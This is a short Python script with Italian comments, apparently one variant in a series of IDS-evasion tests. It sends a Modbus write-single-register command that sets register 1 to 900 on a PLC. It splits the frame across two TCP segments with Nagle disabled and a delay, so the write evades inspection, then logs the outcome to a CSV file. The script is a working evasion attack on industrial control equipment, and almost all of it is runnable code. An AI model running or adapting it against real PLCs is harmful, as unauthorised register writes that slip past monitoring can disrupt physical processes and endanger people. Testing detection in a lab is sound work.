#!/usr/bin/env python3
"""V5 - richiesta Modbus spezzata su due segmenti TCP (evasione per frammentazione)."""
import socket, time, csv
from datetime import datetime, timezone

PLC = "10.10.10.130"
LOG = "varianti_log.csv"

def adesso():
    return datetime.now(timezone.utc).isoformat(timespec="microseconds")

# Richiesta Modbus FC6 (write single register): registro 1 = 900 (0x0384)
#  MBAP: 0001 0000 0006 | unit 00 | PDU: 06 0001 0384
frame = bytes.fromhex("000100000006000600010384")
parte1, parte2 = frame[:8], frame[8:]   # spezza dopo MBAP+unit+function code

s = socket.create_connection((PLC, 502), timeout=5)
s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)  # niente Nagle: due segmenti distinti
t0 = adesso()
s.sendall(parte1)
time.sleep(0.5)          # la pausa forza il secondo segmento
s.sendall(parte2)
risposta = s.recv(256)
s.close()

esito = "ok" if len(risposta) >= 8 and risposta[7] == 0x06 else "errore/eccezione"
riga = [adesso(), "V5", "FC6 reg1=900 spezzata in 2 segmenti TCP", esito]
with open(LOG, "a", newline="") as f:
    csv.writer(f).writerow(riga)
print(*riga)
print("inizio:", t0, "| risposta hex:", risposta.hex())
